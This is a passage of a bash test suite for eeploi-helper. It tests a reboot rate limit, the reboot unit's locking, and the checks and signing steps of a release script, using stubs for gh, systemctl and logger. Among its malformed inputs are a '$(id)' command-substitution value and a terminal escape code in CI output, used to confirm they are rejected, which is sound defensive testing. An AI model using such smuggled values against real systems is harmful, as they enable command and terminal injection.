  mkdir -p "$WORK/reboot-$1"
  printf '%s' "$2" > "$WORK/reboot-$1/reboot"
  chmod 644 "$WORK/reboot-$1/reboot"
}
RB_HEAD='# Written by eeploi-helper (server-reboot): the last reboot it started. Do not edit.'
rb last "$RB_HEAD"$'\nrebooted 2026-11-22T19:00:00Z\n'
RBOOT="$WORK/reboot-last/reboot" NOW_AT=2026-11-22T19:10:00Z refuse "10 minutes after the last: refused, says when" \
  "the last reboot was at 2026-11-22T19:00:00Z: the next is allowed from 2026-11-22T19:15:00Z" server-reboot
nothing_ran "10 minutes after the last"
absent "10 minutes after the last: a time it reads, nothing ignored" "ignored"
RBOOT="$WORK/reboot-last/reboot" NOW_AT=2026-11-22T19:14:59Z refuse "a second short of 15 minutes: refused" "allowed from 2026-11-22T19:15:00Z" server-reboot
RBOOT="$WORK/reboot-last/reboot" NOW_AT=2026-11-22T19:00:00Z refuse "at the same second: refused" "allowed from 2026-11-22T19:15:00Z" server-reboot
RBOOT="$WORK/reboot-last/reboot" NOW_AT=2026-11-22T18:45:00Z refuse "a last reboot 15 minutes ahead: refused" "allowed from 2026-11-22T19:15:00Z" server-reboot
RBOOT="$WORK/reboot-last/reboot" NOW_AT=2026-11-22T18:44:59Z ok "a last reboot more than 15 minutes ahead: ignored, logged" \
  "log: eeploi-helper: server-reboot: the last reboot time is in the future, ignored" server-reboot
RBOOT="$WORK/reboot-last/reboot" NOW_AT=2026-11-22T18:00:00Z ok "a last reboot an hour ahead: reboots" "$REBOOT_TIMER $REBOOT_JOB $WORK/recipes-none/.lock 1800 $WORK/reboot-last/reboot +%Y-%m-%dT%H:%M:%SZ
reboot due " server-reboot
absent "a last reboot an hour ahead: not refused" "allowed from"
RBOOT="$WORK/reboot-last/reboot" NOW_AT=2026-11-22T19:15:00Z ok "15 minutes after the last: reboots" "$REBOOT_TIMER $REBOOT_JOB $WORK/recipes-none/.lock 1800 $WORK/reboot-last/reboot +%Y-%m-%dT%H:%M:%SZ
reboot due " server-reboot
RBOOT="$WORK/reboot-last/reboot" NOW_AT=2026-11-23T08:00:00Z ok "the next day: reboots" "reboot due " server-reboot
SYS="$WORK/system-reboot-timer" RBOOT="$WORK/reboot-last/reboot" NOW_AT=2026-11-22T19:10:00Z ok "pending, in the 15 minutes: pending, not refused" \
  "reboot pending 2026-11-22T19:00:05Z" server-reboot
RBOOT="$WORK/reboot-nofile/reboot" ok "no file: no reboot yet, reboots" "$REBOOT_TIMER $REBOOT_JOB $WORK/recipes-none/.lock 1800 $WORK/reboot-nofile/reboot +%Y-%m-%dT%H:%M:%SZ
reboot due " server-reboot
RBOOT="$WORK/reboot-newdir/reboot" ok "no folder: made root's first" "run: install -d -o root -g root -m 755 $WORK/reboot-newdir
run: systemd-run" server-reboot
rb writable $'rebooted 2026-11-22T19:00:00Z\n'
chmod 666 "$WORK/reboot-writable/reboot"
RBOOT="$WORK/reboot-writable/reboot" NOW_AT=2026-11-23T08:00:00Z refuse "a file writable by others: refused" "untrusted reboot state: $WORK/reboot-writable/reboot" server-reboot
nothing_ran "a file writable by others"
mkdir -p "$WORK/reboot-link"
ln -s "$WORK/reboot-last/reboot" "$WORK/reboot-link/reboot"
RBOOT="$WORK/reboot-link/reboot" NOW_AT=2026-11-23T08:00:00Z refuse "a file that is a link: refused" "untrusted reboot state" server-reboot
rb opendir $'rebooted 2026-11-22T19:00:00Z\n'
chmod 777 "$WORK/reboot-opendir"
RBOOT="$WORK/reboot-opendir/reboot" NOW_AT=2026-11-23T08:00:00Z refuse "a folder writable by others: refused" "untrusted reboot state" server-reboot
chmod 755 "$WORK/reboot-opendir"
rb nonewline 'rebooted 2026-11-22T19:00:00Z'
RBOOT="$WORK/reboot-nonewline/reboot" NOW_AT=2026-11-22T19:10:00Z refuse "a last line without a newline: read" "allowed from 2026-11-22T19:15:00Z" server-reboot
# A trusted file it can't read is ignored and logged, and the reboot goes ahead, even 10 minutes after
# the time in it.
# dropped <name> <file content>: that content, 10 minutes after 19:00: reboots, and says it ignored the file.
dropped() {
  rb "$1" "$2"
  RBOOT="$WORK/reboot-$1/reboot" NOW_AT=2026-11-22T19:10:00Z ok "$1: ignored, logged" \
    "log: eeploi-helper: server-reboot: the last reboot time in $WORK/reboot-$1/reboot can't be read, ignored" server-reboot
  has "$1: reboots" "$REBOOT_TIMER $REBOOT_JOB $WORK/recipes-none/.lock 1800 $WORK/reboot-$1/reboot +%Y-%m-%dT%H:%M:%SZ
reboot due "
}
dropped empty ''
dropped notime "$RB_HEAD"$'\n'
dropped twice $'rebooted 2026-11-22T19:00:00Z\nrebooted 2026-11-22T19:05:00Z\n'
dropped damaged $'rebooted 2026-11-22T19:00:00Z\nreboo\n'
dropped baddate $'rebooted 2026-13-45T19:00:00Z\n'
n=0
# shellcheck disable=SC2016 # the literal $(id) is the point: it is no time
for bad in 'rebooted 2026-11-22T19:00:00' 'rebooted 2026-11-22 19:00:00' 'rebooted 2026-11-22T19:00:00+01:00' 'rebooted $(id)' 'last=2026-11-22T19:00:00Z' ' rebooted 2026-11-22T19:00:00Z'; do
  n=$((n + 1))
  dropped "bad$n" "$bad"$'\n'
done

echo "== server-reboot: the unit's script"
# The script runs in sh with stubs for systemctl, logger and sleep, which write what they were called with
# to $RB/log; the lock is real (flock). systemctl fails when RB_FAIL is set.
# Linux only, as the unit: macOS's sh (bash 3.2) spins on the held lock, where dash and bash 5 don't.
if [ "$(uname)" = Linux ] && command -v flock > /dev/null; then
  RB="$WORK/reboot-unit"
  mkdir -p "$RB/bin"
  for stub in systemctl logger sleep; do
    printf '#!/bin/sh\necho "%s $*" >> "%s/log"\n' "$stub" "$RB" > "$RB/bin/$stub"
  done
  # shellcheck disable=SC2016 # for the stub's shell
  echo '[ -z "${RB_FAIL:-}" ]' >> "$RB/bin/systemctl"
  chmod 755 "$RB/bin/"*
  # unit <lock> <name> <expected log>: the script with that lock, a 1-second wait and the reboot time in
  # $RB_TIME (default $RB/state/reboot); the log is all the stubs wrote, exactly.
  mkdir -p "$RB/state"
  unit() {
    rm -f "$RB/log" "$RB/state/reboot"
    PATH="$RB/bin:$PATH" sh -c "$REBOOT_SH" sh "$1" 1 "${RB_TIME:-$RB/state/reboot}" "${RB_FMT:-+%Y-%m-%dT%H:%M:%SZ}" > /dev/null 2>&1
    CODE=$?
    OUT=$(cat "$RB/log" 2> /dev/null)
    if [ "$OUT" = "$3" ]; then pass; else failure "unit: $2" "exit $CODE, expected:
$3
got:
$OUT"; fi
  }
  # no_time <name>: the last run left no reboot time, and no half-written one.
  no_time() {
    if [ ! -e "$RB/state/reboot" ] && [ ! -e "$RB/state/reboot.new" ]; then pass; else failure "unit: $1: no time written" "$(ls -l "$RB/state")"; fi
  }
  unit "$RB/none.lock" "no lock: reboots, then holds on" $'systemctl reboot\nsleep infinity'
  # The time, right before the reboot, as the helper reads it (D-42).
  UNIT_TIME_RE='^# Written by eeploi-helper \(server-reboot\): the last reboot it started\. Do not edit\.'$'\n''rebooted [0-9]{4}-[0-9]{2}-[0-9]{2}T[0-9]{2}:[0-9]{2}:[0-9]{2}Z$'
  if [[ $(cat "$RB/state/reboot") =~ $UNIT_TIME_RE ]]; then pass; else failure "unit: the time written, right before the reboot" "$(cat "$RB/state/reboot")"; fi
  check "unit: the time, root's alone" test "$(find "$RB/state/reboot" \( -perm -020 -o -perm -002 \))" = ""
  umask_was=$(umask)
  umask 000
  unit "$RB/none.lock" "a umask that lets others write: reboots" $'systemctl reboot\nsleep infinity'
  umask "$umask_was"
  check "unit: a umask that lets others write: the time, root's alone" test "$(find "$RB/state/reboot" \( -perm -020 -o -perm -002 \))" = ""
  touch "$RB/free.lock"
  unit "$RB/free.lock" "a free lock: taken, reboots, then holds on" $'systemctl reboot\nsleep infinity'
  check "unit: a free lock: the time written" test -f "$RB/state/reboot"
  touch "$RB/held.lock"
  flock "$RB/held.lock" sleep 3 &
  held=$!
  for _ in 1 2 3 4 5 6 7 8 9 10; do flock -n "$RB/held.lock" true 2> /dev/null || break; sleep 0.1; done
  unit "$RB/held.lock" "a held lock: no reboot, logged" 'logger -t eeploi-helper -- server-reboot: no reboot, the recipe-run lock was not free within 1 seconds'
  check "unit: a held lock: fails" test "$CODE" = 1
  no_time "a held lock"
  kill "$held" 2> /dev/null
  wait "$held" 2> /dev/null
  touch "$RB/closed.lock"
  chmod 000 "$RB/closed.lock"
  unit "$RB/closed.lock" "a lock it can't open: no reboot, its own log line" 'logger -t eeploi-helper -- server-reboot: no reboot, the recipe-run lock could not be opened'
  check "unit: a lock it can't open: fails" test "$CODE" = 1
  no_time "a lock it can't open"
  RB_FAIL=1 unit "$RB/none.lock" "systemctl reboot fails: logged" $'systemctl reboot\nlogger -t eeploi-helper -- server-reboot: no reboot, systemctl reboot failed'
  check "unit: systemctl reboot fails: fails" test "$CODE" = 1
  no_time "systemctl reboot fails"
  RB_TIME="$RB/nofolder/reboot" unit "$RB/none.lock" "the time can't be written: no reboot, logged" "logger -t eeploi-helper -- server-reboot: no reboot, the time could not be written to $RB/nofolder/reboot"
  check "unit: the time can't be written: fails" test "$CODE" = 1
  # date fails (a format it can't use): no time, no reboot.
  RB_FMT=bad unit "$RB/none.lock" "no time from date: no reboot, logged" "logger -t eeploi-helper -- server-reboot: no reboot, the time could not be written to $RB/state/reboot"
  check "unit: no time from date: fails" test "$CODE" = 1
  no_time "no time from date"
else
  echo "note: not Linux or no flock, the unit's script is not run (CI runs it)"
fi

echo "== bin/release"
# Tags and releases never change (D-26 in DECISIONS.md): bin/release in a copy, a repo with its own origin, a stub
# for gh, and minisign with the recipes test key. The gh stub keeps the release in $GH_STATE/release ("<draft>
# <commit>", true for a draft) and its files in $GH_STATE/assets; publishing makes the tag in $GH_ORIGIN, as GitHub
# does. CI: run list gives runs 42 and 41, newest first (GH_RUNS: that JSON instead; fail: an error), run view
# gives run 42 on the commit on GitHub's main, with a failed job lint and a passed job test (GH_CI: that JSON
# instead, HEAD for that commit; fail: an error). Both through bin/release's own --jq, with jq. GH_ERROR: gh fails with that message instead of "release not found". GH_FAIL: create (the draft is made,
# its files don't upload), extra (a third file), corrupt or badsig (what the download gives), tagrace (a tag made on
# GitHub during the download), publish (the draft stays), noview (publish, and GitHub can't be asked after), late
# (published, then an error), swap (a file changed while it was a draft, seen once published). GH_IMMUTABLE=false:
# the published release is not immutable. GH_OLD: a gh that doesn't know isImmutable. $GH_STATE/log lists the gh calls.
REL="$WORK/release"
mkdir -p "$REL/stubs" "$REL/repo/bin" "$REL/repo/tests" "$REL/gh"
cat > "$REL/stubs/gh" << 'EOF'
#!/usr/bin/env bash
s=$GH_STATE tag=${3:-}
echo "$*" >> "$s/log"
case "$1 $2" in
  "run list" | "run view")
    # GitHub's JSON, through the caller's own --jq, as gh does. HEAD stands for the commit on GitHub's main.
    if [ "$2" = list ]; then
      json=${GH_RUNS-'[{"databaseId":42},{"databaseId":41}]'}
    else
      json=${GH_CI-'{"headSha":"HEAD","event":"push","headBranch":"main","status":"completed","conclusion":"success","jobs":[{"name":"lint","status":"completed","conclusion":"success"},{"name":"test","status":"completed","conclusion":"success"}]}'}
    fi
    filter=
    while [ $# -gt 0 ]; do [ "$1" != --jq ] || filter=$2; shift; done
    [ "$json" != fail ] || { echo "HTTP 502: Bad Gateway" >&2; exit 1; }
    jq -r "$filter" <<< "${json//HEAD/$(git --git-dir="$GH_ORIGIN" rev-parse main)}" ;;
  "api repos/eeploi/helper/immutable-releases")
    [ "$*" = "api repos/eeploi/helper/immutable-releases --jq .enabled" ] || exit 1
    [ "${GH_IMMUTABLE_ON-}" != fail ] || { echo "HTTP 502: Bad Gateway" >&2; exit 1; }
    echo "${GH_IMMUTABLE_ON-true}" ;;
  "release view")
    case "$*" in *isImmutable*) [ -z "${GH_OLD:-}" ] || { echo 'Unknown JSON field: "isImmutable"' >&2; exit 1; } ;; esac
    [ "${GH_FAIL:-}" != noview ] || [ ! -f "$s/tried" ] || { echo "HTTP 502: Bad Gateway" >&2; exit 1; }
    [ -f "$s/release" ] || { echo "${GH_ERROR:-release not found}" >&2; exit 1; }
    read -r draft target < "$s/release"
    assets=$(ls "$s/assets" 2> /dev/null | paste -sd , -)
    case "$*" in
      *"--jq .isDraft") echo "$draft" ;;
      *isDraft,targetCommitish,assets*) echo "$draft $target $assets" ;;
      *isDraft,isImmutable,assets*) echo "$draft ${GH_IMMUTABLE:-true} $assets" ;;
      *) exit 1 ;;
    esac ;;
  "release create")
    shift 3
    files=()
    while [ $# -gt 0 ] && [ "${1#-}" = "$1" ]; do files+=("$1"); shift; done
    [[ " $* " == *" --draft "* ]] || exit 1
    target=
    while [ $# -gt 0 ]; do [ "$1" != --target ] || target=$2; shift; done
    mkdir -p "$s/assets"
    echo "true $target" > "$s/release"
    [ "${GH_FAIL:-}" != create ] || exit 1
    cp "${files[@]}" "$s/assets/"
    [ "${GH_FAIL:-}" != extra ] || echo notes > "$s/assets/notes.txt" ;;
  "release download")
    dir=
    while [ $# -gt 0 ]; do [ "$1" != -D ] || dir=$2; shift; done
    cp "$s/assets/eeploi-helper" "$s/assets/eeploi-helper.minisig" "$dir/"
    case "${GH_FAIL:-}" in
      corrupt) echo changed >> "$dir/eeploi-helper" ;;
      badsig) echo changed > "$dir/eeploi-helper.minisig" ;;
      tagrace) read -r _ target < "$s/release"; git --git-dir="$GH_ORIGIN" update-ref "refs/tags/$tag" "$target" ;;
    esac ;;
  "release edit")
    [ "$4 $5 $6 $#" = "-R eeploi/helper --draft=false 6" ] || exit 1
    : > "$s/tried"
    [ "${GH_FAIL:-}" != publish ] && [ "${GH_FAIL:-}" != noview ] || exit 1
    read -r _ target < "$s/release"
    echo "false $target" > "$s/release"
    git --git-dir="$GH_ORIGIN" update-ref "refs/tags/$tag" "$target"
    # What a draft's file changed between the check and publishing gives.
    [ "${GH_FAIL:-}" != swap ] || echo changed >> "$s/assets/eeploi-helper"
    [ "${GH_FAIL:-}" != late ] || exit 1 ;;
  *) exit 1 ;;
esac
EOF
# CI's test job stands for shellcheck and the tests: these leave a mark when bin/release runs them anyway.
# shellcheck disable=SC2016 # expanded when the stub runs
printf '#!/bin/sh\n: > "$GH_STATE/ran-shellcheck"\n' > "$REL/stubs/shellcheck"
chmod 755 "$REL/stubs"/*
# shellcheck disable=SC2016 # expanded when the copy's tests run
printf ': > "$GH_STATE/ran-tests"\n' > "$REL/repo/tests/run.sh"
cp "$ROOT/bin/release" "$REL/repo/bin/release"
cp "$RKEY.pub" "$REL/repo/minisign.pub"
REL_HELPER="VERSION='1.2.3'
$(grep "^SEMVER_RE=" "$HELPER")
"
printf '%s' "$REL_HELPER" > "$REL/repo/eeploi-helper"
REL_CHANGELOG=$'# Changelog\n\n## Unreleased\n\n## 1.2.3\n\n### Added\n\n- A change.\n\n## 1.2.2\n\n- An older change.\n'
printf '%s' "$REL_CHANGELOG" > "$REL/repo/CHANGELOG.md"
# git without the user's own config (signing, hooks), and never on the real repo (GIT_DIR from a hook, say).
REL_ENV=(-u GIT_DIR -u GIT_WORK_TREE -u GIT_INDEX_FILE GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1
  GH_STATE="$REL/gh" GH_ORIGIN="$REL/origin.git")
rel_git() { env "${REL_ENV[@]}" git -c user.name=Test -c user.email=test@example.com "$@"; }
rel_git init -q --bare "$REL/origin.git"
rel_git -C "$REL/repo" init -q -b main
rel_git -C "$REL/repo" add -A
rel_git -C "$REL/repo" commit -qm one
rel_git -C "$REL/repo" remote add origin "$REL/origin.git"
rel_git -C "$REL/repo" push -q origin main
REL_HEAD=$(rel_git -C "$REL/repo" rev-parse HEAD)
REL_UNDO="check it with gh release view v1.2.3 -R eeploi/helper, delete it with gh release delete v1.2.3 -R eeploi/helper, then run this again"
# rel_expect <exit code> <name> <expected output>: on $CODE and $OUT of a run.
rel_expect() {
  if [ "$CODE" -eq "$1" ] && [[ $OUT == *"$3"* ]]; then pass; else failure "$2" "exit $CODE, expected $1 and: $3
$OUT"; fi
}
# rel_check <exit code> <name> <expected output>: bin/release --check in the copy.
rel_check() {
  OUT=$(cd "$REL/repo" && env "${REL_ENV[@]}" PATH="$REL/stubs:$PATH" bash bin/release --check 2>&1)
  CODE=$?
  rel_expect "$@"
}
# rel_reset: no draft, no release and no v* tag anywhere; what deleting a draft leaves too.
rel_reset() {
  rm -rf "$REL/gh"
  mkdir "$REL/gh"
  rel_untag --git-dir="$REL/origin.git"
  rel_untag -C "$REL/repo"
}
# rel_untag <git options>: no v* tag in that repo.
rel_untag() {
  local ref
  for ref in $(rel_git "$@" for-each-ref --format='%(refname)' 'refs/tags/v*'); do
    rel_git "$@" update-ref -d "$ref"
  done
}
# The overview: what is released, with what key, then every check. The key id from the key's comment line.
REL_KEYID=$(sed -n '1s/.* //p' "$RKEY.pub")
rel_check 0 "release: a new version passes the checks" "  ✓ main is clean and matches GitHub
  ✓ 1.2.3 is higher than every released version
  ✓ CHANGELOG: ## 1.2.3, Unreleased empty
  ✓ CI \`test\` passed on ${REL_HEAD:0:7}
  ✓ immutable releases on, v1.2.3 is free
  ✓ First release: no earlier version

Every check passed. Nothing signed (--check)."
for want in "Previous version   none" "New version        1.2.3" "Commit             ${REL_HEAD:0:7}  main" \
  "Key                $REL_KEYID"; do
  rel_expect 0 "release: the overview has $want" "$want"
done
check "release: the key id read from the key" test -n "$REL_KEYID"
check "release: plain text, no escape codes" test -z "$(grep -F $'\033' <<< "$OUT")"
check "release: --check stops before signing" test -z "$(grep -F 'Sign' <<< "$OUT")"
check "release: asks GitHub whether immutable releases are on" grep -qx 'api repos/eeploi/helper/immutable-releases --jq .enabled' "$REL/gh/log"
GH_IMMUTABLE_ON=false rel_check 1 "release: immutable releases off" "  ✗ eeploi/helper does not have immutable releases on"
GH_IMMUTABLE_ON=fail rel_check 1 "release: GitHub can't say" "  ✗ GitHub did not say whether eeploi/helper has immutable releases"
check "release: no local tests" test ! -e "$REL/gh/ran-tests"
check "release: no local shellcheck" test ! -e "$REL/gh/ran-shellcheck"
check "release: asks CI for ci.yml's runs for the push of the exact commit to main" \
  grep -qxF "run list -R eeploi/helper --commit $REL_HEAD --workflow ci.yml --event push --branch main --limit 1 --json databaseId --jq .[0].databaseId // \"\"" "$REL/gh/log"
check "release: reads run 42's commit, event, branch, result and jobs" grep -q '^run view 42 -R eeploi/helper --json headSha,event,headBranch,status,conclusion,jobs ' "$REL/gh/log"
check "release: CI's job is named test" grep -qx '  test:' "$ROOT/.github/workflows/ci.yml"
printf 'untrusted comment: minisign public key %s\n%s\n' 0000000000000000 "$(sed -n 2p "$RKEY.pub")" > "$REL/repo/minisign.pub"
# Uncommitted, so the checks stop, after the overview.
rel_check 1 "release: the key id from the key, not its comment" "Key                $REL_KEYID"
printf 'untrusted comment: minisign public key %s\nnot a key\n' "$REL_KEYID" > "$REL/repo/minisign.pub"
rel_check 1 "release: a minisign.pub without a key" "  ✗ cannot read the key id from minisign.pub"
OUT=$(cd "$REL/repo" && env "${REL_ENV[@]}" PATH="$REL/stubs:$PATH" bash bin/release --check 9.9.9 2>&1) && CODE=0 || CODE=$?
rel_expect 64 "release: --check with an argument" "usage: bin/release [--check]"
cp "$RKEY.pub" "$REL/repo/minisign.pub"
# CI's job named test on the exact commit, finished and passed: anything else stops the checks.
# rel_ci <commit> <jobs...>: a run's JSON, for a push to main (REL_EVENT, REL_BRANCH: another).
# rel_job <name> <status> <conclusion as JSON>: one of its jobs.
rel_ci() {
  local sha=$1
  shift
  printf '{"headSha":"%s","event":"%s","headBranch":"%s","status":"%s","conclusion":%s,"jobs":[%s]}' "$sha" \
    "${REL_EVENT:-push}" "${REL_BRANCH:-main}" "${REL_STATUS:-completed}" "${REL_CONCLUSION:-\"success\"}" "$(IFS=,; echo "$*")"
}
rel_job() { printf '{"name":"%s","status":"%s","conclusion":%s}' "$1" "$2" "$3"; }
REL_PASSED=$(rel_job test completed '"success"')
GH_RUNS='[]' rel_check 1 "release: no CI run on the commit" "  ✗ CI has no run on main at ${REL_HEAD:0:7} yet"
GH_CI=$(REL_EVENT=pull_request rel_ci HEAD "$REL_PASSED") rel_check 1 "release: a pull request's run doesn't count" \
  "  ✗ CI's run 42 is not for the push to main (pull_request main)"
GH_CI=$(REL_BRANCH=release rel_ci HEAD "$REL_PASSED") rel_check 1 "release: a push to another branch doesn't count" \
  "  ✗ CI's run 42 is not for the push to main (push release)"
GH_RUNS=fail rel_check 1 "release: CI can't be asked" "  ✗ could not ask GitHub for CI on ${REL_HEAD:0:7}"
GH_RUNS='[{"databaseId":"42 43"}]' rel_check 1 "release: a run id that is no number" "  ✗ could not read CI's run on ${REL_HEAD:0:7} (42 43)"
GH_CI=fail rel_check 1 "release: CI's run can't be read" "  ✗ could not read CI's run 42 on ${REL_HEAD:0:7}"
REL_OTHER=0123456789abcdef0123456789abcdef01234567
GH_CI=$(rel_ci $REL_OTHER "$REL_PASSED") rel_check 1 "release: CI's run on another commit" \
  "  ✗ CI's run 42 is not on ${REL_HEAD:0:7} ($REL_OTHER)"
GH_CI=$(rel_ci HEAD "$(rel_job lint completed '"success"')" "$(rel_job 'test (bash 3.2)' completed '"success"')") \
  rel_check 1 "release: only a job named exactly test counts" "  ✗ CI's run 42 on ${REL_HEAD:0:7} has no job named test"
GH_CI=$(rel_ci HEAD "$(rel_job test completed '"failure"')") rel_check 1 "release: CI's test job failed" \
  "  ✗ CI's test job on ${REL_HEAD:0:7} has not passed (completed/failure)"
GH_CI=$(rel_ci HEAD "$(rel_job test completed '"cancelled"')") rel_check 1 "release: CI's test job cancelled" \
  "  ✗ CI's test job on ${REL_HEAD:0:7} has not passed (completed/cancelled)"
GH_CI=$(rel_ci HEAD "$(rel_job test in_progress null)") rel_check 1 "release: CI's test job still running" \
  "  ✗ CI's test job on ${REL_HEAD:0:7} has not passed (in_progress/null)"
GH_CI=$(rel_ci HEAD "$REL_PASSED" "$(rel_job test completed '"failure"')") rel_check 1 "release: two jobs named test, one failed" \
  "  ✗ CI's test job on ${REL_HEAD:0:7} has not passed (completed/success,completed/failure)"
# The run as a whole too: a passed test job in a failed or unfinished run is no pass.
GH_CI=$(REL_CONCLUSION='"failure"' rel_ci HEAD "$(rel_job lint completed '"failure"')" "$REL_PASSED") \
  rel_check 1 "release: a failed run with a passed test job" "  ✗ CI's run 42 on ${REL_HEAD:0:7} has not passed (completed/failure)"
GH_CI=$(REL_STATUS=in_progress REL_CONCLUSION=null rel_ci HEAD "$REL_PASSED") \
  rel_check 1 "release: a run still going with a passed test job" "  ✗ CI's run 42 on ${REL_HEAD:0:7} has not passed (in_progress/null)"
GH_CI=$(rel_ci HEAD "$(rel_job lint completed '"success"')" "$REL_PASSED") rel_check 0 "release: a passed run with a passed test job" \
  "  ✓ CI \`test\` passed on ${REL_HEAD:0:7}"
# gh's own text in a failure: printable only.
GH_CI=$(rel_ci HEAD "$(rel_job test completed '"fail\u001b[2Jure"')") rel_check 1 "release: no control character from GitHub" \
  "has not passed (completed/fail[2Jure)"
check "release: no escape in the failure" test -z "$(grep -F $'\033' <<< "$OUT")"
echo "false $REL_HEAD" > "$REL/gh/release"
rel_check 1 "release: a release of this version stops the checks" \
  "  ✗ eeploi/helper already has a release v1.2.3: releases are immutable, release a new version"
echo "true $REL_HEAD" > "$REL/gh/release"
rel_check 1 "release: a draft of this version stops the checks, with how to delete it" \
  "  ✗ eeploi/helper has a draft release v1.2.3, left by a run that stopped: $REL_UNDO"
rel_reset
GH_ERROR="HTTP 502: Bad Gateway" rel_check 1 "release: a gh error is no answer" \
  "  ✗ could not ask GitHub for a release v1.2.3: HTTP 502: Bad Gateway"
GH_OLD=1 rel_check 1 "release: a gh without isImmutable stops the checks" \
  '  ✗ could not ask GitHub for a release v1.2.3: Unknown JSON field: "isImmutable"'

# The changelog has no dates, and the pull request that raises VERSION empties Unreleased (D-34).
# rel_commit <file> <text>: the file in the copy, committed and on its origin, as the checks need.
rel_commit() {
  printf '%s' "$2" > "$REL/repo/$1"
  if ! { rel_git -C "$REL/repo" commit -qam "$1" && rel_git -C "$REL/repo" push -q origin main; }; then
    failure "rel_commit: $1 not committed and pushed" "$2"
  fi
}
rel_changelog() { rel_commit CHANGELOG.md "$1"; }
# rel_swap <from> <to>: the good changelog with its first <from> replaced by <to>. bash 3.2 reads an unquoted
# pattern's # as an anchor, and keeps the quotes of a quoted replacement. No & in <to>: bash 5.2 replaces it.
rel_swap() {
  local from=$1 to=$2 text
  text=${REL_CHANGELOG/"$from"/$to}
  [ "$text" != "$REL_CHANGELOG" ] || failure "rel_swap: no $from in the changelog" "$REL_CHANGELOG"
  rel_changelog "$text"
}
REL_NOHEADING="  ✗ CHANGELOG.md does not start with ## Unreleased, then ## 1.2.3 (without a date): move the Unreleased lines under it"
rel_swap $'## 1.2.3\n\n### Added\n\n- A change.\n\n' ''
rel_check 1 "release: no heading for this version" "$REL_NOHEADING"
rel_swap '## 1.2.3' '## 1.2.3 (2026-11-22)'
rel_check 1 "release: a date on the version's heading" "$REL_NOHEADING"
rel_swap '## 1.2.3' '## 1.2.3 (unreleased)'
rel_check 1 "release: the version's heading still unreleased" "$REL_NOHEADING"
rel_swap '## 1.2.3' '### 1.2.3'
rel_check 1 "release: the version at another level" "$REL_NOHEADING"
rel_swap $'## Unreleased\n\n' ''
rel_check 1 "release: no Unreleased heading" "$REL_NOHEADING"
rel_swap $'## Unreleased\n\n## 1.2.3\n' $'## 1.2.3\n\n## Unreleased\n'
rel_check 1 "release: Unreleased below the version" "$REL_NOHEADING"
rel_swap $'## Unreleased\n' $'## Unreleased\n\n## 1.2.2\n'
rel_check 1 "release: another version right below Unreleased" "$REL_NOHEADING"
rel_changelog ''
rel_check 1 "release: an empty changelog" "$REL_NOHEADING"
rel_swap $'## Unreleased\n' $'## Unreleased\n\n- A change for later.\n'
rel_check 1 "release: a line under Unreleased" "  ✗ CHANGELOG.md has lines under ## Unreleased: move them under ## 1.2.3"
rel_swap $'## Unreleased\n' $'## Unreleased\n\n### Fixed\n'
rel_check 1 "release: a heading under Unreleased" "  ✗ CHANGELOG.md has lines under ## Unreleased"
rel_swap $'## Unreleased\n' $'## Unreleased\n\n\n'
rel_check 0 "release: blank lines under Unreleased" "  ✓ CHANGELOG: ## 1.2.3, Unreleased empty"
rel_swap $'### Added\n\n- A change.\n\n' ''
rel_check 1 "release: nothing under the version" "  ✗ CHANGELOG.md has nothing under ## 1.2.3"
rel_changelog "$REL_CHANGELOG"
# Only a version self-update installs (D-35): its SEMVER_RE, read from the helper.
for bad in 1.2.010 1.2.10000; do
  rel_commit eeploi-helper "${REL_HELPER/1.2.3/$bad}"
  rel_check 1 "release: VERSION $bad, which self-update refuses" "  ✗ $bad is not a version self-update installs"
done
rel_commit eeploi-helper "$(grep -v '^SEMVER_RE=' <<< "$REL_HELPER")"
rel_check 1 "release: no SEMVER_RE in the helper" "  ✗ cannot read SEMVER_RE from eeploi-helper"
rel_commit eeploi-helper "$REL_HELPER"
REL_HEAD=$(rel_git -C "$REL/repo" rev-parse HEAD)

# All of bin/release, signing with the test key, through a terminal (it asks for the key password).
# rel_script: bin/release in the copy, through script for a terminal (util-linux or BSD).
rel_script() {
  local run=(env "${REL_ENV[@]}" PATH="$REL/stubs:$PATH" HELPER_KEY="$RKEY.sec" timeout 20 script)
  if grep -q util-linux < <(script --version 2> /dev/null); then
    "${run[@]}" -qec "bash bin/release" /dev/null
  else
    "${run[@]}" -q /dev/null bash bin/release
  fi
}
# rel_run <answer> <exit code> <name> <expected output>: bin/release, the answer typed at its question.
# The input stays open until it ends: at the end of its input, BSD script types an end of file before the answer.
rel_run() {
  rm -f "$REL/ended"
  OUT=$({ printf '%s\n' "$1"; while [ ! -e "$REL/ended" ]; do sleep 0.1; done; } \
    | { cd "$REL/repo" && rel_script 2>&1
      echo "$?" > "$REL/ended"; })
  read -r CODE < "$REL/ended"
  rm -f "$REL/repo/eeploi-helper.minisig"
  shift
  rel_expect "$@"
}
# rel_draft <name>: the release is still a draft, and this run made no tag here.
rel_draft() {
  check "$1: still a draft" grep -q '^true ' "$REL/gh/release"
  check "$1: no tag here" test -z "$(rel_git -C "$REL/repo" tag -l v1.2.3)"
}
# rel_left <mode> <name> <expected output>: bin/release with GH_FAIL=<mode> stops while the release is a draft,
# says so with how to delete it, and v1.2.3 is on neither side.
rel_left() {
  GH_FAIL=$1 rel_run y 1 "$2" " $3: nothing was published and v1.2.3 was not made. A draft release v1.2.3 may be left on GitHub: $REL_UNDO"
  rel_draft "$2"
  check "$2: no tag on GitHub" test -z "$(rel_git --git-dir="$REL/origin.git" tag -l v1.2.3)"
}
if command -v script > /dev/null && command -v timeout > /dev/null; then
  rel_run n 1 "release: no at the question" " stopped: nothing signed, nothing published"
  check "release: the question comes after the checks" grep -qF "Sign 1.2.3?" <<< "$OUT"
  check "release: nothing signed after a no" test -z "$(grep -F -e 'signed, signature' -e 'Password' <<< "$OUT")"
  check "release: no gh release call after a no" test -z "$(grep -E '^release (create|edit)' "$REL/gh/log")"
  rel_reset

  rel_left create "release: the draft's files don't upload" "could not create the draft"
  rel_check 1 "release: the draft left by a failed run stops the next one" "  ✗ eeploi/helper has a draft release v1.2.3, left by a run that stopped"
  rel_reset
  rel_left extra "release: a third file in the draft" \
    "the draft is not a draft on ${REL_HEAD:0:7} with only eeploi-helper and eeploi-helper.minisig (true $REL_HEAD eeploi-helper,eeploi-helper.minisig,notes.txt)"
  rel_reset
  rel_left corrupt "release: the draft's file is not the signed one" "the draft's eeploi-helper is not the signed file"
  rel_reset
  rel_left badsig "release: the draft's signature doesn't verify" "the draft's signature does not verify"
  rel_reset
  name="release: a tag made on GitHub since the checks"
